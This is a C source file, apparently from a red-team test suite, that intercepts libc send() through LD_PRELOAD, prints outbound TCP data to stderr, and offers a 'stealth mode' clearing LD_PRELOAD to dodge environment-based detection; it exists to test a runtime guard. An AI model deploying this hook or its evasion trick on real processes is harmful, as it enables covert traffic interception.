// AegisGuard Red Team Suite (Phase 1 PoC: LD_PRELOAD / GOT-PLT Hooking)
// Target: ONLY our own target-app/client binary inside the isolated Linux VM.
//
// Interposes libc's send() via LD_PRELOAD to observe/tamper outbound TCP messages.
// Supports AEGIS_HOOK_UNSET_ENV=1 to erase LD_PRELOAD from the environment before
// main() runs, proving that runtime-guard's dl_iterate_phdr + dladdr symbol checks
// detect the hook even when getenv("LD_PRELOAD") is bypassed.

#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>

typedef ssize_t (*real_send_fn)(int sockfd, const void *buf, size_t len, int flags);
static real_send_fn g_real_send = NULL;

__attribute__((constructor))
static void hook_init(void) {
    g_real_send = (real_send_fn)dlsym(RTLD_NEXT, "send");
    const char *stealth = getenv("AEGIS_HOOK_UNSET_ENV");
    if (stealth && strcmp(stealth, "1") == 0) {
        unsetenv("LD_PRELOAD");
        fprintf(stderr, "[ld-preload-hook] Stealth mode: cleared LD_PRELOAD env var before main()\n");
    }
}

ssize_t send(int sockfd, const void *buf, size_t len, int flags) {
    int saved_errno = errno;
    real_send_fn fn = g_real_send;
    if (!fn) {
        fn = (real_send_fn)dlsym(RTLD_NEXT, "send");
        g_real_send = fn;
    }

    if (buf && len > 0) {
        int show = len > 256 ? 256 : (int)len;
        fprintf(stderr, "[ld-preload-hook] Intercepted libc send() (%zu bytes): %.*s",
                len, show, (const char *)buf);
    }

    if (!fn) {
        errno = ENOSYS;
        return -1;
    }
    errno = saved_errno;
    return fn(sockfd, buf, len, flags);
}
